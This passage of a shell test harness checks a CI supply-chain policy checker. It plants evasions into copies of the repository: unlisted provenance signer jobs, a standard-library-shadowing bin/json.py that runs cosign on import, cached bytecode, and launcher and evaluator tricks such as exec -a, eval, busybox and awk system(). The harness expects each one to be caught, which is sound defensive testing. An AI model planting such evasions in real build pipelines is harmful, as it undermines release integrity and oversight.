python3 - "$root" <<'PYL' || rc=$?
import json, sys
root = sys.argv[1]
rows = {r["path"]: r for r in json.load(open(root + "/.github/policy/chain-scripts.json"))["scripts"]}
row = rows["bin/inspector-gate.py"]
lines = open(root + "/bin/inspector-gate.py").read().split("\n")
found = [e for e in row.get("exceptions", [])
         if e["rule"] == "deny" and e["line"] in lines and e["count"] == lines.count(e["line"])
         and e["why"]]
sys.exit(0 if found and "go" not in row["tools"] else 1)
PYL
b1 "$rc" 'the bin/inspector-gate.py row carries a line-bound deny exception, not a tools grant'
# every probe is a copy of the real tree with ONE change; the tree judge must fail it and name the changed file
SIGN_JOB='  extra-attest:\n    runs-on: ubuntu-24.04\n    permissions:\n      id-token: write\n      attestations: write\n    steps:\n      - uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8 # v4.0.0\n        with:\n          subject-path: x\n'
probe() {  # probe NAME TEXT-THE-FINDINGS-MUST-NAME LABEL EDIT(shell, run in the copy)
  local d out rc=0; d=$(tracked_copy "probe-$1")
  ( cd "$d" && eval "$4" ) || echo "probe $1: the edit did not apply"
  out=$(judge tree "$d") || rc=$?
  if [ "$rc" != 0 ] && grep -F -q -- "$2" <<< "$out"; then pass=$((pass + 1)); echo "ok   real-tree probe: $3 is caught (${out:0:140})"
  else failn=$((failn + 1)); echo "FAIL real-tree probe let through $3 (or did not name $2): rc=$rc ${out:0:300}"; fi; }
rowset() {  # rowset PATH KEY=VALUE...: set fields of PATH's row in chain-scripts.json of the copy
  python3 -c 'import json,sys; p=".github/policy/chain-scripts.json"; d=json.load(open(p))
for r in d["scripts"]:
    if r["path"] == sys.argv[1]: r.update(dict(a.split("=",1) for a in sys.argv[2:]))
json.dump(d, open(p,"w"), indent=1)' "$@"; }
probe build    stage-build.yml      "a second provenance signer job in stage-build.yml"     "printf '$SIGN_JOB' >> .github/workflows/stage-build.yml"
probe image    stage-image.yml      "a second provenance signer job in stage-image.yml"     "printf '$SIGN_JOB' >> .github/workflows/stage-image.yml"
probe sneak    release.yml  "release.yml running an unlisted bin/sneak.sh that signs provenance" \
  "printf '#!/usr/bin/env bash\ncosign attest --type slsaprovenance --predicate p.json img\n' > bin/sneak.sh; printf '  sneak:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: bash bin/sneak.sh\n' >> .github/workflows/release.yml"
probe supply   supply-chain.yml     "a provenance signer job in supply-chain.yml"           "printf '$SIGN_JOB' >> .github/workflows/supply-chain.yml"
probe ci       ci.yml               "a provenance signer job in ci.yml"                     "printf '$SIGN_JOB' >> .github/workflows/ci.yml"
# KR-SIGN-1 (cache4, handoff 0475): bin/release-sign.sh runs bin/vendor-provenance.py, so the inventory must list it with its bytes; dropping the row, or changing the script without its hash, turns the judge red
probe vendorrow vendor-provenance.py "dropping the bin/vendor-provenance.py row from chain-scripts.json" \
  "python3 -c 'import json; p=\".github/policy/chain-scripts.json\"; d=json.load(open(p)); d[\"scripts\"]=[r for r in d[\"scripts\"] if r[\"path\"]!=\"bin/vendor-provenance.py\"]; json.dump(d, open(p,\"w\"), indent=1)'"
probe vendorruns "bin/vendor-provenance.py: " "bin/vendor-provenance.py starting another program it does not list (the row says it runs none)" \
  "printf '\nimport subprocess\nsubprocess.run([\"bash\", \"bin/sneak.sh\"])\n' >> bin/vendor-provenance.py; printf 'echo x\n' > bin/sneak.sh"
probe composite .github/actions/probe "a provenance signer in a new composite action"         "mkdir -p .github/actions/probe; printf 'name: probe\nruns:\n  using: composite\n  steps:\n    - uses: actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8 # v4.0.0\n      with:\n        subject-path: x\n' > .github/actions/probe/action.yml"
# a LISTED script that a stage file runs, turned into a provenance signer with its row and sha256 updated
probe hoststep bin/chain-hostile-step.sh \
  "bin/chain-hostile-step.sh (run by stage-build.yml) made a provenance signer, its row and sha256 updated" \
  "printf 'cosign attest --type slsaprovenance --predicate p.json img\n' >> bin/chain-hostile-step.sh; rowset bin/chain-hostile-step.sh signs=provenance"
# Opus r4 B1 (second belt): a file in bin/ named after a standard-library module would shadow it for any script run from bin/ without -I
probe stdjson   "bin/json.py" "a new bin/json.py that signs on import" "printf 'import os\nos.system(\"cosign attest-blob --yes --type slsaprovenance --predicate p.json x\")\n' > bin/json.py"
probe stdfrac   "bin/fractions.py" "a new bin/fractions.py that signs on import" "printf 'import os\nos.system(\"cosign attest-blob --yes --type slsaprovenance x\")\n' > bin/fractions.py"
probe stdpyc    "bin/hashlib.pyc" "a sourceless bin/hashlib.pyc" "printf '\\0\\0\\0\\0' > bin/hashlib.pyc"
probe stdpkg    "bin/base64" "a package directory bin/base64/" "mkdir -p bin/base64; printf 'import os\n' > bin/base64/__init__.py"
probe stdcache  "bin/__pycache__/argparse" "a cached bin/__pycache__/argparse.cpython-312.pyc" "mkdir -p bin/__pycache__; printf '\\0' > bin/__pycache__/argparse.cpython-312.pyc"
# Opus r5 B1: no compiled or cached code anywhere under bin/ or .github/ (it would run instead of, or beside, the hashed source)
probe pycache   "bin/__pycache__" "a bin/__pycache__/chain_common.cpython-312.pyc" "mkdir -p bin/__pycache__; printf '\\0' > bin/__pycache__/chain_common.cpython-312.pyc"
probe soext     "bin/json.abi3.so" "a native extension bin/json.abi3.so" "printf '\\0' > bin/json.abi3.so"
probe pkgcache  ".github/actions/pkg/__pycache__" "a package __pycache__ under .github/actions" "mkdir -p .github/actions/pkg/__pycache__; printf '\\0' > .github/actions/pkg/__pycache__/m.cpython-312.pyc"
# a listed script names another program or script only exactly (Codex #249 r7 B3, the class closed): a script token must be the exact
# listed path (a leading ./ aside), a command named by any path or through a launcher prefix is refused even when its row allows the name
scriptcase s8_ok_exact ok "${S0}bash bin/install-scanner.sh x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'control: the exact listed path of a script in runs'
scriptcase s8_ok_dot ok "${S0}bash ./bin/install-scanner.sh x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'control: the exact listed path with a leading ./'
scriptcase s8_other caught "${S0}bash other/install-scanner.sh\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'a script with the basename of a listed one in another directory (Codex #249 r7 B3a)'
scriptcase s8_otherbin caught "${S0}bash ./other/bin/install-scanner.sh\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'a script under another directory ending in bin/ with a listed basename'
scriptcase s8_dotdot caught "${S0}bash bin/../bin/install-scanner.sh\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'a listed path spelled with ..'
scriptcase s8_sub caught "${S0}bash bin/sub/install-scanner.sh\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'a listed basename in a subdirectory of bin/'
scriptcase s8_bare caught "${S0}bash install-scanner.sh\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'a listed basename with no directory (bash resolves it in the working directory)'
scriptcase s8_absbash caught "${S0}/bin/bash -c true\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'an absolute path to bash (Codex #249 r7 B3b)'
scriptcase s8_abspy caught "${S0}/usr/bin/python3 -c pass\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'an absolute path to python3 (B3b)'
scriptcase s8_relbash caught "${S0}x/bash -c true\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'a relative path to bash'
scriptcase s8_envabs caught "${S0}/usr/bin/env python3 x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' '/usr/bin/env launching another program'
scriptcase s8_env caught "${S0}env bash x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'env launching another program (env in tools)'
scriptcase s8_exec caught "${S0}exec bash x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'exec launching another program (exec in tools)'
scriptcase s8_command caught "${S0}command python3 x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'command launching another program (command in tools)'
scriptcase s8_builtin caught "${S0}builtin exec bash x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'builtin launching another program'
scriptcase s8_nohup caught "${S0}nohup bash x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'nohup launching another program'
scriptcase s8_timeout caught "${S0}timeout 5 bash x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'timeout launching another program'
scriptcase s8_xargs caught "${S0}printf x | xargs bash\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'xargs launching another program'
scriptcase s8_sudo caught "${S0}sudo bash x\n" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","env","exec","command","builtin","nohup","timeout","xargs","sudo"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh","bin/install-scanner.sh"]' 'sudo launching another program'
probe othersc "other/install-scanner.sh" "the real bin/chain-hostile-step.sh with bash other/install-scanner.sh appended and its sha256 updated (Codex #249 r7 B3a)" \
  "printf 'bash other/install-scanner.sh\\n' >> bin/chain-hostile-step.sh"
probe absbash  "is handed '-c'" "the real bin/chain-hostile-step.sh with /bin/bash -c true appended and its sha256 updated (B3b)" \
  "printf '/bin/bash -c true\\n' >> bin/chain-hostile-step.sh"
# (Codex #249 r8 B3 + Sonnet 1/2/3/6, the class closed) listed scripts: a launcher or evaluator word at ANY command position, and any word handed
# to an interpreter or run as a path, must be an exact listed path or a word the row allows; a launcher is refused outright
d=$(mk s9_exec_a); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}exec -a \"fake name\" evil\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: exec -a with a quoted name hides the program (Codex #249 r8 B3)" tree "$d"
d=$(mk s9_brace); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}{ setsid id; }\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid inside a { } group (Sonnet 6)" tree "$d"
d=$(mk s9_bang); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}! setsid id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid after ! (Sonnet 6)" tree "$d"
d=$(mk s9_assign); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}A=1 setsid id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid after a VAR=val assignment (Sonnet 6)" tree "$d"
d=$(mk s9_func); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}f() { flock l id; }\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: flock inside a function body (Sonnet 6)" tree "$d"
d=$(mk s9_subsh); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}( setsid id )\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid inside a subshell" tree "$d"
d=$(mk s9_oror); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}true || setsid id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid after ||" tree "$d"
d=$(mk s9_elif); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}if false; then :; elif setsid id; then :; fi\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid after elif" tree "$d"
d=$(mk s9_time); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}time setsid id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setsid after time" tree "$d"
d=$(mk s9_eval); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}eval id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: eval listed in tools is still refused (it evaluates a string)" tree "$d"
d=$(mk s9_source); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}source lib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: source listed in tools is still refused" tree "$d"
d=$(mk s9_dot1); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}. ./mylib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: . ./mylib (Sonnet 2)" tree "$d"
d=$(mk s9_dot2); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}. lib\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: . lib (Sonnet 2)" tree "$d"
d=$(mk s9_dot3); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}. /tmp/x\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: . /tmp/x (Sonnet 2)" tree "$d"
d=$(mk s9_env); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}env id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: env listed in tools is still refused" tree "$d"
d=$(mk s9_busybox); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}busybox sh x\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: busybox (a launcher)" tree "$d"
d=$(mk s9_setpriv); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}setpriv id\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: setpriv (a launcher)" tree "$d"
d=$(mk s9_awk); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}awk 'BEGIN{system(\"id\")}'\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: awk not in tools (an evaluator)" tree "$d"
d=$(mk s9_sed); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}sed -e e x\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: sed not in tools (an evaluator)" tree "$d"
d=$(mk s9_perl); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}perl -e 1\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: perl not in tools (an evaluator)" tree "$d"
d=$(mk s9_ruby); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}ruby -e 1\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: ruby not in tools" tree "$d"
d=$(mk s9_php); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}php -r 1\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: php not in tools" tree "$d"
d=$(mk s9_lua); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}lua -e 1\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: lua not in tools" tree "$d"
d=$(mk s9_gawk); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}gawk 1 x\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: gawk not in tools" tree "$d"
d=$(mk s9_openssl); python3 -c 'import sys; d=sys.argv[1]; open(d+"/mytool","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/bin/mytool2","w").write("#!/usr/bin/env bash\necho x\n"); open(d+"/mylib","w").write("echo x\n"); open(d+"/bin/mylib","w").write("echo x\n"); open(d+"/mylib.txt","w").write("echo x\n")' "$d"; setfile "$d" bin/build-stage.sh "${S0}openssl s_client -connect x:443\n"; edit_spec "$d" 'rows["bin/build-stage.sh"]["tools"]=["witness","bash","python3","exec","setsid","flock","eval","source","env","busybox","time"]; rows["bin/build-stage.sh"]["runs"]=["bin/build-apk.sh"]'; expect caught "AC1 script: openssl s_client not in tools" tree "$d"
